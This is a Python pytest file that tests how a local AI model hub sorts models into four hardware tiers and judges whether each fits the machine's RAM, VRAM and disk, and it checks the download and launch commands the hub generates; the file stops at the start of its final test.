"""Four-tier planning, preferred selection, local roster and fit judgement."""

from __future__ import annotations

import copy
from pathlib import Path

import pytest

from local_ai_hub.catalog import ModelCatalog, is_local_only
from local_ai_hub.tiers import (
    DISK_MODEL_FACTOR,
    RAM_LOW_WATERMARK,
    TIER_ORDER,
    build_all_tiers,
    build_tier_plan,
    evaluate_model,
    ram_free_low,
    vram_free_low,
)


def _by_id(plans: list[dict]) -> dict[str, dict]:
    return {p["tier"]["id"]: p for p in plans}


@pytest.mark.parametrize(
    ("available", "expected"),
    [
        (7.0, True),  # 44.5% of 15.72 GB
        (7.86, True),  # 50%
        (8.64, True),  # 55% below/at boundary uses strict <
        (8.80, False),  # 56%
    ],
)
def test_ram_free_low_uses_documented_55_percent_watermark(available: float, expected: bool) -> None:
    assert RAM_LOW_WATERMARK == 0.55
    hardware = {"memory": {"total_gb": 15.72, "available_gb": available}}
    assert ram_free_low(hardware) is expected
    assert ram_free_low({"memory": {"total_gb": 0, "available_gb": 1}}) is False
    assert ram_free_low({"memory": {"total_gb": 16, "available_gb": None}}) is False


def test_vram_free_low_uses_55_percent_watermark() -> None:
    assert vram_free_low({"accelerator": {"vram_total_gb": 8.0, "vram_free_gb": 4.39}}) is True
    assert vram_free_low({"accelerator": {"vram_total_gb": 8.0, "vram_free_gb": 4.4}}) is False
    assert vram_free_low({"accelerator": {"vram_total_gb": 0, "vram_free_gb": 0}}) is False


def test_four_tiers_generated_on_reference_machine(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict
) -> None:
    result = build_all_tiers(tiers_data, reference_hardware, catalog)
    plans = result["tiers"]
    assert [p["tier"]["id"] for p in plans] == list(TIER_ORDER)
    for plan in plans:
        assert plan["summary"]["category_count"] >= 6
        assert "warnings" in plan["summary"]
        assert plan["hardware_profile"]["vram_gb"] == 8.0


def test_four_tiers_generated_on_high_end_machine(
    tiers_data: dict, catalog: ModelCatalog, high_end_hardware: dict
) -> None:
    result = build_all_tiers(tiers_data, high_end_hardware, catalog)
    assert len(result["tiers"]) == 4
    plans = _by_id(result["tiers"])
    assert plans["extreme"]["hardware_profile"]["vram_gb"] == 16.0


def test_extreme_preferred_models(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict, fake_installed_map: dict
) -> None:
    extreme = build_tier_plan(
        next(t for t in tiers_data["tiers"] if t["id"] == "extreme"),
        reference_hardware,
        catalog,
        installed=fake_installed_map,
    )
    by_cat = {c["category"]: c for c in extreme["categories"]}
    assert by_cat["text"]["primary"]["model"]["id"] == "qwen4-35b-a3b-local"
    assert by_cat["video"]["primary"]["model"]["id"] == "minimax-h3-ref2va-local"
    assert by_cat["upscale"]["primary"]["model"]["id"] == "seedvr2-7b-int8-local"
    assert by_cat["3d"]["primary"]["model"]["id"] == "trellis-2-int8-local"


def test_hard_preferred_models(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict, fake_installed_map: dict
) -> None:
    hard = build_tier_plan(
        next(t for t in tiers_data["tiers"] if t["id"] == "hard"),
        reference_hardware,
        catalog,
        installed=fake_installed_map,
    )
    by_cat = {c["category"]: c for c in hard["categories"]}
    assert by_cat["text"]["primary"]["model"]["id"] == "qwen3.8-27b"
    assert by_cat["image"]["primary"]["model"]["id"] == "qwen-image-2.1-int8-local"
    # Hard tier must include SSD streaming strategy.
    assert hard["summary"]["has_disk_streaming"] or hard["tier"]["budgets"]["disk_stream_gb"] > 0


def test_hard_tier_prefers_resident_model_over_ssd_streaming_on_low_memory_machine(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict
) -> None:
    import copy

    hw = copy.deepcopy(reference_hardware)
    hw["gpus"][0]["vram_total_gb"] = 6.0
    hw["gpus"][0]["vram_free_gb"] = 5.5
    hw["accelerator"]["vram_total_gb"] = 6.0
    hw["accelerator"]["vram_free_gb"] = 5.5
    hw["memory"]["total_gb"] = 8.0
    hw["memory"]["available_gb"] = 6.0
    hw["profile"]["vram_gb"] = 6.0
    hw["profile"]["ram_gb"] = 8.0
    hard = next(t for t in tiers_data["tiers"] if t["id"] == "hard")
    plan = build_tier_plan(hard, hw, catalog, installed={})
    by_cat = {c["category"]: c for c in plan["categories"]}
    primary = by_cat["text"]["primary"]
    assert primary is not None
    # A resident ("ideal"/"good") candidate exists, so hard tier must not
    # promote a model that only runs via SSD streaming ("extreme").
    assert primary["fit"]["fit"] != "extreme"
    assert primary["model"]["id"] != "qwen3.8-27b"
    assert primary["fit"]["usable"] is True

    # The streaming model remains a valid hard-tier candidate, just ranked below
    # resident candidates.
    streaming = evaluate_model(catalog.require("qwen3.8-27b"), hw, hard)
    assert streaming["fit"] == "extreme"
    assert streaming["usable"] is True


def test_non_author_machine_never_selects_uninstalled_local_only_models(
    tiers_data: dict, catalog: ModelCatalog, high_end_hardware: dict
) -> None:
    """A clean 16GB/32GB desktop has none of the author's local_match files."""

    for tier_id in TIER_ORDER:
        plan = build_tier_plan(
            next(t for t in tiers_data["tiers"] if t["id"] == tier_id),
            high_end_hardware,
            catalog,
            installed={},
        )
        primaries = [c["primary"] for c in plan["categories"] if c["primary"]]
        for primary in primaries:
            assert not is_local_only(primary["model"])
            assert primary["downloadable"] is True
        expected_download = round(sum(p["model"]["size_gb"] * DISK_MODEL_FACTOR for p in primaries), 2)
        assert plan["summary"]["estimated_download_gb"] == expected_download

    extreme = build_tier_plan(
        next(t for t in tiers_data["tiers"] if t["id"] == "extreme"),
        high_end_hardware,
        catalog,
        installed={},
    )
    by_cat = {c["category"]: c for c in extreme["categories"]}
    assert by_cat["text"]["primary"]["model"]["id"] == "qwen4-35b-a3b"
    assert by_cat["text"]["primary"]["downloadable"] is True
    assert by_cat["audio"]["primary"]["model"]["id"] == "faster-whisper-medium"
    assert by_cat["upscale"]["primary"]["model"]["id"] == "realesrgan-x4plus"
    assert by_cat["3d"]["primary"]["model"]["id"] == "trellis-2"
    assert extreme["summary"]["covered_categories"] == 6

    # On a clean 16GB/32GB desktop every tier covers all six categories now
    # that downloadable audio/upscale/3D entries exist.
    for tier_id in TIER_ORDER:
        plan = build_tier_plan(
            next(t for t in tiers_data["tiers"] if t["id"] == tier_id),
            high_end_hardware,
            catalog,
            installed={},
        )
        assert plan["summary"]["covered_categories"] == 6, tier_id


def test_disk_stream_budget_is_capped_by_model_size_after_download(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict
) -> None:
    hw = reference_hardware
    # Uninstalled 29.8GB model: 50GB free covers download (31.29GB) + 8GB headroom,
    # so the streaming window is the downloaded weights themselves (29.8GB),
    # never more than disk_cap or the file size.
    hw["data_disk"] = {"mount": "E:\\", "total_gb": 500.0, "free_gb": 50.0}
    hw["model_disk"] = hw["data_disk"]
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    model = catalog.require("qwen4-35b-a3b-local")
    fit = evaluate_model(model, hw, tiers["extreme"])
    assert fit["disk_stream_gb"] == 29.8
    assert fit["disk_stream_gb"] <= min(tiers["extreme"]["budgets"]["disk_stream_gb"], model["size_gb"])
    from local_ai_hub.tiers import ram_reserve_gb

    reserve = ram_reserve_gb(tiers["extreme"]["budgets"])
    expected = round(7.25 + min(12.5, 15.72 - reserve) + 29.8, 2)
    assert fit["usable_memory_gb"] == expected
    assert fit["vram_cap_gb"] == 7.25
    assert fit["ram_reserved_gb"] == reserve
    assert fit["fit"] == "extreme"
    assert fit["usable"] is True


def test_installed_model_fit_is_stable_when_free_disk_drops(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict
) -> None:
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    model = catalog.require("qwen4-35b-a3b-local")
    fits = []
    for free_gb in (80.0, 21.0, 18.0):
        hw = copy.deepcopy(reference_hardware)
        disk = {"mount": "E:\\", "total_gb": 500.0, "free_gb": free_gb}
        hw["data_disk"] = disk
        hw["model_disk"] = disk
        installed = {"installed": True, "paths": ["E:/models/qwen.gguf"], "disk": disk, "local_size_gb": 29.8}
        fit = evaluate_model(model, hw, tiers["extreme"], installed=installed)
        assert fit["fit"] == "extreme", free_gb
        assert fit["usable"] is True, free_gb
        assert fit["disk_stream_gb"] == 29.8
        fits.append(fit)
    assert [f["usable_memory_gb"] for f in fits] == [fits[0]["usable_memory_gb"]] * 3

    # Below the 8GB pagefile/temp headroom the installed model is not usable,
    # and the reason names disk headroom rather than mislabelling it as RAM.
    hw = copy.deepcopy(reference_hardware)
    low = {"mount": "E:\\", "total_gb": 500.0, "free_gb": 7.0}
    hw["data_disk"] = low
    hw["model_disk"] = low
    installed = {"installed": True, "paths": ["E:/models/qwen.gguf"], "disk": low, "local_size_gb": 29.8}
    fit_low = evaluate_model(model, hw, tiers["extreme"], installed=installed)
    assert fit_low["fit"] == "insufficient" and fit_low["usable"] is False
    assert any("页面文件/临时余量" in reason for reason in fit_low["reasons"])


def test_uninstalled_model_with_insufficient_disk_is_never_usable(
    tiers_data: dict, catalog: ModelCatalog, high_end_hardware: dict
) -> None:
    hw = copy.deepcopy(high_end_hardware)
    disk = {"mount": "E:\\", "total_gb": 500.0, "free_gb": 5.0}
    hw["data_disk"] = disk
    hw["model_disk"] = disk
    model = catalog.require("qwen4-35b-a3b")
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    fit = evaluate_model(model, hw, tiers["extreme"])
    assert fit["fit"] == "insufficient"
    assert fit["usable"] is False
    assert fit["disk_stream_gb"] == 0.0
    assert any("下载后不足" in reason for reason in fit["reasons"])
    assert all(
        evaluate_model(model, hw, tier, installed={"installed": False})["usable"] is False for tier in tiers.values()
    )


def test_planning_uses_stable_total_ram_and_reports_basis(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict
) -> None:
    hw = reference_hardware
    hw["memory"] = {"total_gb": 15.72, "available_gb": 1.03, "used_percent": 93.4}
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    model = catalog.require("qwen3.8-27b")
    fit_low = evaluate_model(model, hw, tiers["hard"])
    from local_ai_hub.tiers import ram_reserve_gb

    reserve = ram_reserve_gb(tiers["hard"]["budgets"])
    # Planning stays on total RAM even when available RAM drops to 1GB.
    expected_offload = round(min(12.0, 15.72 - reserve), 2)
    assert fit_low["ram_offload_gb"] == expected_offload
    assert fit_low["fit"] == "good"
    assert fit_low["uses_disk_streaming"] is False
    assert any("可用内存偏低" in warning for warning in fit_low["warnings"])

    hw["memory"]["available_gb"] = 14.0
    fit_high = evaluate_model(model, hw, tiers["hard"])
    assert fit_high["ram_offload_gb"] == fit_low["ram_offload_gb"]
    assert fit_high["usable_memory_gb"] == fit_low["usable_memory_gb"]

    plan = build_tier_plan(tiers["extreme"], hw, catalog)
    basis = plan["summary"]["planning_basis"]
    assert basis["ram_basis"] == "total"
    assert basis["ram_total_gb"] == 15.72
    assert basis["ram_available_gb"] == 14.0
    assert basis["ram_planning_gb"] == 15.72
    assert basis["disk_mount"] == "E:\\"


def test_installed_model_only_needs_pagefile_headroom_on_disk(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict
) -> None:
    hw = reference_hardware
    disk = {"mount": "E:\\", "total_gb": 500.0, "free_gb": 50.0}
    hw["data_disk"] = disk
    hw["model_disk"] = disk
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    model = catalog.require("qwen4-35b-a3b-local")
    installed = {"installed": True, "paths": ["E:/models/qwen.gguf"], "disk": disk, "local_size_gb": 29.8}
    fit = evaluate_model(model, hw, tiers["extreme"], installed=installed)
    # 8GB headroom instead of 29.8*1.05+8=39.29 -> disk_ok; streaming capacity
    # is the 29.8GB weight file itself, not a 42GB slice of free space.
    assert fit["installed"] is True
    assert fit["disk_stream_gb"] == 29.8
    assert fit["fit"] == "extreme"
    assert fit["usable"] is True


def test_requirement_fields_are_surfaced_as_warnings(
    tiers_data: dict, catalog: ModelCatalog, high_end_hardware: dict
) -> None:
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    model = catalog.require("qwen4-35b-a3b")
    # Force a machine with less VRAM than the catalog's minimum threshold.
    hw = high_end_hardware
    hw["gpus"][0]["vram_total_gb"] = 2.0
    hw["accelerator"]["vram_total_gb"] = 2.0
    fit = evaluate_model(model, hw, tiers["extreme"])
    assert fit["requirements"]["min_vram_gb"] == 8.0
    assert fit["requirements"]["recommended_ram_gb"] == 24.0
    assert fit["requirements"]["min_disk_gb"] == 34.0
    assert any("最低配置门槛" in w for w in fit["warnings"])
    assert fit["below_min_requirements"]


def test_empty_category_notes_reflect_real_reason(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict
) -> None:
    tiers = {t["id"]: t for t in tiers_data["tiers"]}

    class LocalOnlyCatalog:
        def categories(self):
            return catalog.categories()

        def models(self, category=None):
            if category == "audio":
                return [catalog.require("faster-whisper-medium-local")]
            return []

    clean = build_tier_plan(tiers["extreme"], reference_hardware, LocalOnlyCatalog(), installed={})
    audio_note = next(c for c in clean["categories"] if c["category"] == "audio")["note"]
    assert "只有本机专属条目" in audio_note and "local_overrides.json" in audio_note
    assert "切换到更高档位" not in audio_note

    # On CPU-only extreme, media candidates exist but fail for a concrete reason;
    # the highest tier must not suggest switching to a higher tier.
    cpu_hw = {
        "accelerator": {"has_cuda": False, "vram_total_gb": 0.0},
        "memory": {"total_gb": 16.0},
        "gpus": [],
        "data_disk": {"free_gb": 100.0},
        "disks": [],
    }
    cpu_plan = build_tier_plan(tiers["extreme"], cpu_hw, catalog, installed={})
    upscale_note = next(c for c in cpu_plan["categories"] if c["category"] == "upscale")["note"]
    assert "候选但均不满足" in upscale_note and "NVIDIA GPU" in upscale_note
    assert "切换到更高档位" not in upscale_note


def test_load_tiers_validates_budget_types(tmp_path: Path) -> None:
    from local_ai_hub.config import AppPaths
    from local_ai_hub.tiers import TierConfigError, load_tiers

    paths = AppPaths.resolve(data_dir=tmp_path)
    import json

    data = json.loads(paths.tiers_file.read_text(encoding="utf-8"))
    data["tiers"][0]["budgets"]["ram_offload_gb"] = "8"
    bad = tmp_path / "bad_tiers.json"
    bad.write_text(json.dumps(data), encoding="utf-8")
    import pytest

    with pytest.raises(TierConfigError):
        load_tiers(bad)


def test_llama_launch_includes_repo_hint_and_binds_localhost(catalog: ModelCatalog) -> None:
    from local_ai_hub.tiers import launch_for_model

    commands = launch_for_model(catalog.require("qwen3.8-27b"), {"installed": False, "paths": []})
    joined = "\n".join(commands)
    assert "模型未安装" in joined
    assert "huggingface.co/" in joined
    assert "UD-IQ3_S" in joined
    assert "--include" in joined
    assert "--model" in joined

    local_cmds = launch_for_model(catalog.require("qwen4-35b-a3b-local"), {"installed": False, "paths": []})
    local_joined = "\n".join(local_cmds)
    assert "0.0.0.0" not in local_joined
    assert "127.0.0.1" in local_joined

    # ComfyUI launch honestly says a workflow must be supplied by the user.
    comfy_cmds = launch_for_model(catalog.require("realesrgan-x4plus"))
    comfy_joined = "\n".join(comfy_cmds)
    assert "realesrgan_x4plus" in comfy_joined
    assert "需自备工作流" in comfy_joined
    assert "占位说明" not in comfy_joined
    assert "模板" not in comfy_joined
    assert "服务端口 8188" in comfy_joined
    assert "https://github.com/xinntao/Real-ESRGAN" in comfy_joined
    assert not (Path(__file__).resolve().parent.parent / "src/local_ai_hub/data/workflows").exists()

    sdxl_cmds = launch_for_model(catalog.require("sdxl-base-1.0"))
    sdxl_joined = "\n".join(sdxl_cmds)
    assert "huggingface-cli download stabilityai/stable-diffusion-xl-base-1.0" in sdxl_joined
    assert "sd_xl_base_1.0.safetensors" in sdxl_joined
    assert "--local-dir" in sdxl_joined and "models/checkpoints" in sdxl_joined
    assert ".json" not in sdxl_joined
    # Free-text workflow notes must never be treated as a download destination.
    assert "放入 UpscaleModelLoader" not in comfy_joined
    assert "ComfyUI/models 对应子目录" in comfy_joined
    custom = {
        **catalog.require("sdxl-base-1.0"),
        "deploy": {
            "comfyui": {
                "workflow": "sdxl_base_txt2img",
                "port": 8188,
                "download": {"repo": "org/repo", "file": "demo.safetensors", "dest": "{MODEL_DIR}/ckpt"},
            }
        },
    }
    custom_joined = "\n".join(launch_for_model(custom, context={"model_root": "/models"}))
    assert 'huggingface-cli download org/repo --include "*demo.safetensors*"' in custom_joined
    assert "--local-dir" in custom_joined

    # Python downloadable model shows an actionable HF download hint with file.
    whisper_cmds = launch_for_model(catalog.require("faster-whisper-medium"), {"installed": False, "paths": []})
    whisper_joined = "\n".join(whisper_cmds)
    assert "huggingface-cli download Systran/faster-whisper-medium" in whisper_joined
    for filename in ("model.bin", "config.json", "tokenizer.json", "vocabulary.txt"):
        assert f'--include "{filename}"' in whisper_joined, filename


def test_llama_filename_extension_and_explicit_filename(catalog: ModelCatalog) -> None:
    from local_ai_hub.tiers import launch_for_model

    model = catalog.require("qwen3.8-27b")
    base = {**model, "deploy": {"llama_cpp": {**model["deploy"]["llama_cpp"], "file": "AD-IQ2_XS"}}}
    joined = "\n".join(launch_for_model(base, {"installed": False, "paths": []}, context={"model_root": "/models"}))
    assert "AD-IQ2_XS.gguf" in joined and ".gguf.gguf" not in joined
    dotted = {**model, "deploy": {"llama_cpp": {**model["deploy"]["llama_cpp"], "file": "already.gguf"}}}
    joined_dotted = "\n".join(
        launch_for_model(dotted, {"installed": False, "paths": []}, context={"model_root": "/models"})
    )
    assert "already.gguf" in joined_dotted and ".gguf.gguf" not in joined_dotted
    named = {
        **model,
        "deploy": {"llama_cpp": {**model["deploy"]["llama_cpp"], "file": "AD-IQ2_XS", "filename": "exact-name.gguf"}},
    }
    joined_named = "\n".join(
        launch_for_model(named, {"installed": False, "paths": []}, context={"model_root": "/models"})
    )
    assert "exact-name.gguf" in joined_named and "AD-IQ2_XS.gguf" not in joined_named


def test_hf_cache_installed_whisper_uses_snapshot_directory(catalog: ModelCatalog, tmp_path: Path) -> None:
    from local_ai_hub.tiers import launch_for_model

    cache = tmp_path / "models--Systran--faster-whisper-medium"
    snapshot = cache / "snapshots" / "rev123"
    snapshot.mkdir(parents=True)
    (snapshot / "model.bin").write_bytes(b"x")
    (snapshot / "config.json").write_text("{}", encoding="utf-8")
    commands = launch_for_model(
        catalog.require("faster-whisper-medium"),
        {"installed": True, "paths": [str(cache), str(snapshot / "model.bin")]},
    )
    joined = "\n".join(commands)
    assert str(snapshot) in joined
    assert f"WhisperModel(r'{cache}')" not in joined

    # A cache without refs/main still resolves to the snapshot holding weights.
    (cache / "snapshots" / "empty").mkdir()
    commands2 = launch_for_model(
        catalog.require("faster-whisper-medium"),
        {"installed": True, "paths": [str(cache)]},
    )
    assert str(snapshot) in "\n".join(commands2)


def test_extreme_all_local_roster_includes_every_installed_model(
    tiers_data: dict,
    catalog: ModelCatalog,
    reference_hardware: dict,
    fake_installed_map: dict,
) -> None:
    extreme = build_tier_plan(
        next(t for t in tiers_data["tiers"] if t["id"] == "extreme"),
        reference_hardware,
        catalog,
        installed=fake_installed_map,
    )
    roster = extreme["all_local_roster"]
    roster_ids = {entry["model"]["id"] for entry in roster}
    expected = set(fake_installed_map.keys())
    assert expected <= roster_ids
    assert extreme["summary"]["all_local_count"] == len(expected)
    assert extreme["summary"]["roster_count"] == len(roster)
    assert extreme["summary"]["local_ready_count"] <= extreme["summary"]["category_count"]
    assert extreme["all_local_total_gb"] > 0
    # Every roster entry carries launch commands.
    for entry in roster:
        assert isinstance(entry["launch"], list)


def test_easy_roster_is_not_all_local(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict, fake_installed_map: dict
) -> None:
    easy = build_tier_plan(
        next(t for t in tiers_data["tiers"] if t["id"] == "easy"),
        reference_hardware,
        catalog,
        installed=fake_installed_map,
    )
    assert easy["all_local_roster"] == []
    assert easy["summary"]["all_local_count"] == 0


def test_fit_judgement_levels(tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict) -> None:
    tiers = {t["id"]: t for t in tiers_data["tiers"]}

    # Small 4B ollama on easy: fully resident -> ideal.
    small = catalog.require("qwen3.5-4b")
    fit = evaluate_model(small, reference_hardware, tiers["easy"])
    assert fit["fit"] == "ideal"
    assert fit["usable"] is True

    # 27B on hard: VRAM + RAM offload -> good.
    large = catalog.require("qwen3.8-27b")
    fit = evaluate_model(large, reference_hardware, tiers["hard"])
    assert fit["fit"] == "good"
    assert fit["usable"] is True

    # 35B-A3B local on extreme: disk streaming -> extreme.
    local_35b = catalog.require("qwen4-35b-a3b-local")
    fit = evaluate_model(local_35b, reference_hardware, tiers["extreme"])
    assert fit["fit"] == "extreme"
    assert fit["uses_disk_streaming"] is True
    assert fit["usable"] is True

    # Same huge model on easy: over the tier size cap -> insufficient.
    fit = evaluate_model(local_35b, reference_hardware, tiers["easy"])
    assert fit["fit"] == "insufficient"
    assert fit["usable"] is False


def test_extreme_keeps_bold_candidate_with_real_bottleneck_label(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict
) -> None:
    """榨干档不因显存/内存紧隐藏模型：保留大胆尝试，但明确写风险而非“能用”。"""

    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    low = copy.deepcopy(reference_hardware)
    low["accelerator"].update({"vram_total_gb": 2.0, "vram_free_gb": 1.5, "has_cuda": True})
    low["memory"].update({"total_gb": 32.0, "available_gb": 22.0})
    low["gpus"][0].update({"vram_total_gb": 2.0, "vram_free_gb": 1.5})
    low["disks"][0]["free_gb"] = 200.0
    low["data_disk"]["free_gb"] = 200.0
    model = copy.deepcopy(catalog.require("qwen4-35b-a3b-local"))
    model.update({"size_gb": 70.0, "min_disk_gb": 70.0, "recommended_ram_gb": 64.0})

    fit = evaluate_model(model, low, tiers["extreme"])
    assert fit["usable"] is True and fit["fit"] == "extreme"
    assert fit["bold_attempt"] is True
    assert fit["uses_disk_streaming"] is False
    assert fit["fit_reason_code"] == "bold_vram_short"
    assert "显存不足" in fit["fit_label"] and "可能无法运行" in fit["fit_label"]
    assert any("大胆尝试" in w and "可能无法运行" in w for w in fit["warnings"])
    assert "可能写入磁盘" not in fit["fit_label"]

    # 内存是真瓶颈时标“内存不足，可能写入磁盘”，但不写成绝对能跑。
    low_mem = copy.deepcopy(reference_hardware)
    low_mem["memory"].update({"total_gb": 8.0, "available_gb": 4.0})
    low_mem["disks"][0]["free_gb"] = 200.0
    low_mem["data_disk"]["free_gb"] = 200.0
    mem_fit = evaluate_model(model, low_mem, tiers["extreme"])
    assert mem_fit["fit"] == "extreme" and mem_fit["bold_attempt"] is True and mem_fit["usable"] is True
    assert mem_fit["fit_reason_code"] == "bold_ram_short"
    assert "内存不足" in mem_fit["fit_label"] and "可能写入磁盘" in mem_fit["fit_label"]
    assert any("大胆尝试" in w and "可能写入磁盘" in w for w in mem_fit["warnings"])

    # 非榨干档同一资源仍如实判不可用，不一刀切放开。
    hard_fit = evaluate_model(model, low, tiers["hard"])
    assert hard_fit["fit"] == "insufficient" and hard_fit["usable"] is False

    class FakeCatalog:
        def __init__(self, m: dict):
            self._m = m

        def categories(self):
            return [{"id": "text", "name": "文本"}]

        def models(self, category=None):
            return [self._m] if category in (None, "text") else []

    installed_local = {"qwen4-35b-a3b-local": {"installed": True, "local_size_gb": 70.0}}
    plan = build_tier_plan(tiers["extreme"], low, FakeCatalog(model), installed=installed_local)
    assert plan["summary"]["bold_attempt_count"] >= 1
    assert plan["summary"]["has_disk_streaming"] is False
    assert plan["tier"]["may_write_disk"] is False
    primary = plan["categories"][0]["primary"]
    assert primary is not None and primary["fit"]["bold_attempt"] is True
    assert "大胆尝试" in plan["summary"]["resource_note"]
    assert "不保证能跑通" in plan["summary"]["resource_note"]

    # 磁盘不够时仍如实不可用，不因榨干档而放行。
    no_disk = copy.deepcopy(low)
    no_disk["disks"][0]["free_gb"] = 10.0
    no_disk["data_disk"]["free_gb"] = 10.0
    disk_fit = evaluate_model(model, no_disk, tiers["extreme"])
    assert disk_fit["fit"] == "insufficient" and disk_fit["usable"] is False
    assert disk_fit["fit_reason_code"] == "insufficient_disk"


def test_insufficient_on_cpu_only_machine_for_media_categories(tiers_data: dict, catalog: ModelCatalog) -> None:
    cpu_hw = {
        "accelerator": {"has_cuda": False, "vram_total_gb": 0.0},
        "memory": {"total_gb": 16.0},
        "gpus": [],
        "data_disk": {"free_gb": 100.0},
        "disks": [],
    }
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    image = catalog.require("qwen-image-2.1-int8-local")
    fit = evaluate_model(image, cpu_hw, tiers["hard"])
    assert fit["fit"] == "insufficient"
    assert fit["usable"] is False

    # A small text model can still run from system RAM on CPU; the hard tier
    # allows "tight" fits, so it stays usable.
    text = catalog.require("qwen3.5-4b")
    fit = evaluate_model(text, cpu_hw, tiers["hard"])
    assert fit["fit"] in {"good", "tight", "ideal"}
    assert fit["usable"] is True


def test_16gb_card_runs_27b_fully_resident(tiers_data: dict, catalog: ModelCatalog, high_end_hardware: dict) -> None:
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    model = catalog.require("qwen3.8-27b")
    fit = evaluate_model(model, high_end_hardware, tiers["hard"])
    assert fit["fit"] == "ideal"
    assert fit["fit_label"] == "全量驻留"
    assert fit["usable"] is True
    assert fit["vram_cap_gb"] == 15.25
    assert fit["vram_reserved_gb"] == 0.75
    assert fit["needs_offload"] is False


def test_fit_invariants_ideal_is_usable_and_more_vram_never_hurts(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict, high_end_hardware: dict
) -> None:
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    for model in catalog.models():
        for tier in tiers.values():
            low = evaluate_model(model, reference_hardware, tier)
            high = evaluate_model(model, high_end_hardware, tier)
            for fit in (low, high):
                if fit["fit"] == "ideal":
                    assert fit["usable"] is True, (model["id"], tier["id"], fit)
            if low["usable"]:
                assert high["usable"] is True, (model["id"], tier["id"])
        # Already installed models still evaluate to a usable fit under the same tier when uninstalled fit is usable.
        installed = {
            model["id"]: {"installed": True, "local_size_gb": model["size_gb"], "paths": [], "matched_files": []}
        }
        for tier in (tiers["hard"], tiers["extreme"]):
            base = evaluate_model(model, high_end_hardware, tier)
            with_install = evaluate_model(model, high_end_hardware, tier, installed=installed)
            assert isinstance(with_install["usable"], bool)
            if base["fit"] == "ideal" and model["size_gb"] <= 8:
                assert with_install["usable"] is True


def test_24gb_card_is_not_blocked_by_reference_tier_size_caps(
    tiers_data: dict, catalog: ModelCatalog, high_end_hardware: dict
) -> None:
    import copy

    hw = copy.deepcopy(high_end_hardware)
    hw["gpus"][0]["vram_total_gb"] = 24.0
    hw["gpus"][0]["vram_free_gb"] = 22.0
    hw["accelerator"]["vram_total_gb"] = 24.0
    hw["accelerator"]["vram_free_gb"] = 22.0
    hw["profile"]["vram_gb"] = 24.0
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    model = catalog.require("qwen3.8-27b")
    # Tier size caps are intent guardrails and are not scaled up by a 24 GB
    # card: easy/balanced stay lightweight and reject a 12 GB model, while
    # hard/extreme accept it on hardware merit.
    for tier_id in ("easy", "balanced"):
        capped = evaluate_model(model, hw, tiers[tier_id])
        assert capped["usable"] is False, tier_id
        assert capped["tier_size_cap_gb"] == float(tiers[tier_id]["budgets"]["max_model_size_gb"])
        assert any("档位定位上限" in r for r in capped["reasons"]), tier_id
    for tier_id in ("hard", "extreme"):
        fit = evaluate_model(model, hw, tiers[tier_id])
        assert fit["usable"] is True, (tier_id, fit["fit"], fit["warnings"])
        assert not any("超出档位" in w for w in fit["warnings"]), tier_id
        assert fit["fit"] in {"ideal", "good"}


def test_cpu_only_16gb_machine_plans_are_sane(tiers_data: dict, catalog: ModelCatalog) -> None:
    cpu_hw = {
        "accelerator": {"has_cuda": False, "vram_total_gb": 0.0},
        "memory": {"total_gb": 16.0},
        "gpus": [],
        "data_disk": {"free_gb": 100.0},
        "disks": [],
    }
    tiers = {t["id"]: t for t in tiers_data["tiers"]}

    # Easy must not be empty: a 4B model fits in 16GB system RAM.
    small = evaluate_model(catalog.require("qwen3.5-4b"), cpu_hw, tiers["easy"])
    assert small["fit"] == "ideal"
    assert small["fit_label"] == "可驻留内存"
    assert small["disk_stream_gb"] == 0.0
    assert small["ram_offload_gb"] == 0.0

    result = build_all_tiers(tiers_data, cpu_hw, catalog)
    plans = _by_id(result["tiers"])
    assert plans["easy"]["summary"]["covered_categories"] >= 1
    # CPU-only must never promote 27B/35B via fake disk streaming.
    for tier_id in ("hard", "extreme"):
        for cat in plans[tier_id]["categories"]:
            primary = cat.get("primary")
            if primary:
                assert primary["model"]["size_gb"] <= 9.0
                assert primary["model"]["id"] not in {"qwen3.8-27b", "qwen4-35b-a3b-local", "qwen4-35b-a3b"}
                assert primary["fit"]["uses_disk_streaming"] is False

    # Audio fallback must not claim "needs offload" when nothing is offloaded.
    whisper = evaluate_model(catalog.require("faster-whisper-small-local"), cpu_hw, tiers["easy"])
    assert whisper["fit"] == "ideal"
    assert "卸载" not in whisper["fit_label"]


def test_requirement_tolerance_accepts_gib_rounded_hardware(
    tiers_data: dict, catalog: ModelCatalog, reference_hardware: dict
) -> None:
    tiers = {t["id"]: t for t in tiers_data["tiers"]}
    # Reference machine reports GiB (15.72 for a marketed 16 GB laptop); a 16 GB
    # threshold must not emit false "below minimum/recommended" warnings.
    reference_hardware["memory"]["total_gb"] = 15.72
    min_model = catalog.require("qwen3.6-35b-a3b")
    min_fit = evaluate_model(min_model, reference_hardware, tiers["extreme"])
    assert "内存 15.72 GB < 最低 16 GB" not in " ".join(min_fit["warnings"])
    rec_model = catalog.require("gemma4-12b")
    rec_fit = evaluate_model(rec_model, reference_hardware, tiers["extreme"])
    assert "内存建议 16 GB（当前 15.72 GB）" not in " ".join(rec_fit["warnings"])

    reference_hardware["memory"]["total_gb"] = 15.0
    low = evaluate_model(min_model, reference_hardware, tiers["extreme"])
    assert any("最低 16 GB" in w for w in low["warnings"])


def test_uninstalled_download_and_launch_share_target_dir(catalog: ModelCatalog, tmp_path: Path) -> None:
